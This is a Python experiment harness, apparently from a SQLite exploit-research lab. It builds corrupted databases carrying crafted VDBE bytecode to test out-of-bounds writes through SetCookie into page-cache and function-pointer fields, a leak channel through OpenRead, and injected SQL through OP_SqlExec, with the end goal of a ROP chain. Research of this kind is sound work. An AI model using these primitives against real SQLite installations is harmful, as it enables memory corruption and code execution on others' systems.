#!/usr/bin/env python3
"""experiments.py - follow-up lab tests for vdbe-rop (SetCookie scope, OpenRead leak channel,
OP_SqlExec with dsc strings). Run after build.sh. Writes logs to ./exp_logs/."""
import os, subprocess, sys, struct, importlib.util
HERE = os.path.dirname(os.path.abspath(__file__))
WORK = os.environ.get('WORK', '/tmp/vdbe-rop')
SIM = os.path.join(WORK, 'sim_rop')
SQLITE = os.environ.get('SQLITE', '/tmp/heap-prim/sqlite3_354')
RUN = os.path.join(WORK, 'exp')
OUT = os.path.join(HERE, 'exp_logs')
os.makedirs(RUN, exist_ok=True)
os.makedirs(OUT, exist_ok=True)
sys.path.insert(0, HERE)
import gen_rop2 as G2
_g = os.path.join(HERE, '..', 'vdbe-target', 'gen_vdbe.py')
_spec = importlib.util.spec_from_file_location('gen_rop', _g)
G = importlib.util.module_from_spec(_spec); _spec.loader.exec_module(G)

def s32(x):
    x &= 0xffffffff
    return x - 0x100000000 if x >= 0x80000000 else x

def op_(opcode, p4type=0, p5=0, p1=0, p2=0, p3=0, p4=0, nExec=0, nCycle=0):
    b = bytearray(G.op(opcode, p4type, p5, p1, p2, p3, p4))
    b[24:32] = (nExec & ((1 << 64) - 1)).to_bytes(8, 'little')
    b[32:40] = (nCycle & ((1 << 64) - 1)).to_bytes(8, 'little')
    return bytes(b)

def build_db(db, ops, nrows=3):
    for f in (db,):
        try: os.remove(f)
        except FileNotFoundError: pass
    payload = G2.payload_from_ops(*ops)
    T = G.make_db(db, G.R_DEF, G.K_DEF, SQLITE)
    G.corrupt_and_patch(db, T, payload)
    G.add_n_and_trap(db, SQLITE, nrows)

def run(name, ops, env=None, nrows=3, sql=None, dump=False):
    db = os.path.join(RUN, name + '.db'); out = os.path.join(RUN, name + '_out.db')
    for f in (db, out):
        try: os.remove(f)
        except FileNotFoundError: pass
    build_db(db, ops, nrows)
    e = dict(os.environ)
    if sql is not None:
        sf = os.path.join(RUN, name + '.sql')
        open(sf, 'wb').write(sql.encode() + b'\0')
        e['XZ_FAKE_FILE'] = sf
    if env: e.update(env)
    p = subprocess.run([SIM, 'run', db, out], capture_output=True, env=e, timeout=30)
    log = (p.stdout + p.stderr).decode('utf-8', 'replace')
    open(os.path.join(OUT, name + '.log'), 'w').write(log)
    vac = [l for l in log.splitlines() if l.startswith('VACUUM')]
    segv = [l for l in log.splitlines() if l.startswith('NBSEGV')]
    # copy the output DB too (small)
    if os.path.exists(out):
        try: os.replace(out, os.path.join(OUT, name + '_out.db'))
        except OSError: pass
    return p.returncode, (vac[0] if vac else ''), (segv[0] if segv else ''), log

def show(tag, rc, vac, segv):
    print('%-28s rc=%-4d %s %s' % (tag, rc, vac[:95], segv))

# ---------------------------------------------------------------- SetCookie scope
# P1 = database index: 0=main, 1=temp, 2=vacuum_db (attached by VACUUM)
for p1 in (0, 1, 2, 3):
    ops = (G.op(101, p1=p1, p2=0, p3=0x11223344), G.op(G.OP_HALT, p1=0, p2=0), b'')
    name = 'sc_p1_%d' % p1
    rc, vac, segv, log = run(name, ops, env={'NB_SETCOOKIE': '1'})
    show(name, rc, vac, segv)
    for l in log.splitlines():
        if l.startswith('NBSETCOOKIE'): print('    ' + l[:150])

# offsets inside page 1 / pcache slot (slot size = 4368 = 4096 + 56 + 80 + 136)
# slot dir: -1092 -> slot 18 aData+36? (address = aData + 36 + 4*idx; -4368 + 36 + ... )
# To hit slot-1 aData+0: 4*idx = -4368 - 36 -> idx = -1101 (not multiple of 4 -> 36+4*idx)
# Target another slot's page header field (idx*4 = -4368 + 36 + 4*k)
for idx in (-1092, -1083, 1055, 1069, 1079):
    ops = (G.op(101, p1=2, p2=idx, p3=0x41424344), G.op(G.OP_HALT, p1=0, p2=0), b'')
    name = 'sc_idx_%d' % idx
    rc, vac, segv, log = run(name, ops, env={'NB_SETCOOKIE': '1', 'NB_MEMPAGE': '1', 'NB_LOG': '1'})
    show(name, rc, vac, segv)
    for l in log.splitlines():
        if l.startswith('NBSETCOOKIE'):
            print('    ' + l[:150]); break
    # look for the written bytes in the output DB
    p = os.path.join(OUT, name + '_out.db')
    if os.path.exists(p):
        b = open(p, 'rb').read()
        offs = [i for i in range(len(b) - 3) if b[i:i+4] == b'ABCD']
        print('    out size=%d ABCD at %s' % (len(b), offs[:6]))

# SetCookie at MemPage fields with NB_LOG to see aData address / detect crash
# MemPage offsets: aData at +80 (idx 1069), pBb at +72, aDataEnd +88, pDbPage +112,
# xCellSize +120 (idx 1079), xParseCell +128 (idx 1081)
for idx in (1073, 1075, 1077, 1081):
    ops = (G.op(101, p1=2, p2=idx, p3=0x41424344), G.op(G.OP_HALT, p1=0, p2=0), b'')
    name = 'sc_idx_%d' % idx
    rc, vac, segv, log = run(name, ops, env={'NB_SETCOOKIE': '1', 'NB_MEMPAGE': '1'})
    show(name, rc, vac, segv)

# ---------------------------------------------------------------- OpenRead OOB -> register
# P1=3: apCsr[3] = aVar[0].u (var0=segid), flags stays MEM_Int(4)
ops = (G.op(113, p1=3, p2=3, p3=0), G.op(G.OP_HALT, p1=0, p2=0), b'')
rc, vac, segv, log = run('or_p1_3_halt', ops, env={'NB_OPTRACE': '1'})
show('or_p1_3_halt', rc, vac, segv)
for l in log.splitlines():
    if l.strip().startswith('NVAR 0 ') or l.startswith('NBPC pc=1'):
        print('    ' + l[:150])
print('    (tail) ' + log.splitlines()[-1][:120] if log.splitlines() else '')

# OpenRead P1=3 -> OP_Variable(1 -> r4) -> OP_ResultRow(4,1)
op0 = G.op(113, p1=3, p2=3, p3=0)
op1 = G.op(79, p1=1, p2=4)                       # OP_Variable var1 -> r4
op2 = op_(85, p1=4, p2=1)[:22]                  # OP_ResultRow r4, 1 col
rc, vac, segv, log = run('or_p1_3_leakreg', (op0, op1, op2), env={'NB_OPTRACE': '1'})
show('or_p1_3_leakreg', rc, vac, segv)
for l in log.splitlines():
    if l.strip().startswith('NVAR 0 ') or l.strip().startswith('NMEM 4 '):
        print('    ' + l[:150])

# OpenRead P1=4 -> aVar[0].z overwritten, flags stays 4; then OP_Variable(1 -> r4) -> ResultRow
op0 = G.op(113, p1=4, p2=3, p3=0)
op1 = G.op(79, p1=1, p2=4)
op2 = op_(85, p1=4, p2=1)[:22]
rc, vac, segv, log = run('or_p1_4_var', (op0, op1, op2), env={'NB_OPTRACE': '1'})
show('or_p1_4_var', rc, vac, segv)
for l in log.splitlines():
    if l.strip().startswith('NVAR 0 '):
        print('    ' + l[:150])

# ---------------------------------------------------------------- OP_SqlExec dsc-like strings
def sqlcase(name, sql, nrows=3, tail_halt=True):
    op0 = G.op(G.OP_SQLEXEC, p4type=G.P4_STATIC, p4=0x5353a0, p1=1)
    op1 = G.op(G.OP_HALT, p1=0, p2=0) if tail_halt else G.op(G.OP_NOOP, p1=1, p2=3)
    return run(name, (op0, op1, b''), env={'NB_SQLERR': '1', 'NB_OPTRACE': '1'}, nrows=nrows, sql=sql)

for nm, sql in [
    ('sq_sel1', 'SELECT 1'),
    ('sq_ws_on', 'PRAGMA writable_schema=ON;'),
    ('sq_ws_off', 'PRAGMA writable_schema=OFF;'),
    ('sq_rollback', 'ROLLBACK'),
    ('sq_integrity', 'PRAGMA integrity_check'),
    ('sq_fk_off', 'PRAGMA foreign_keys=OFF;'),
    ('sq_analyze', 'ANALYZE sqlite_schema;'),
    ('sq_jm_wal', 'PRAGMA journal_mode=WAL'),
    ('sq_jm_del', 'PRAGMA journal_mode=DELETE'),
    ('sq_selmaster', 'SELECT 1 FROM sqlite_master LIMIT 1'),
    ('sq_dropidx', 'DROP INDEX IF EXISTS "%w"'),
    ('sq_begin', 'BEGIN EXCLUSIVE;'),
    ('sq_def_fk', 'PRAGMA defer_foreign_keys = 1'),
    ('sq_sync', 'PRAGMA synchronous = 0'),
    ('sq_pgc', 'PRAGMA page_count'),
    ('sq_tablist', 'PRAGMA table_list'),
    ('sq_attach_fmt', "ATTACH '%q' AS '%q'; -- clock=%d"),
]:
    rc, vac, segv, log = sqlcase(nm, sql)
    show(nm, rc, vac, segv)
    for l in log.splitlines():
        if l.startswith('NBSQLEXEC'):
            print('    ' + l[:160]); break
print('DONE')
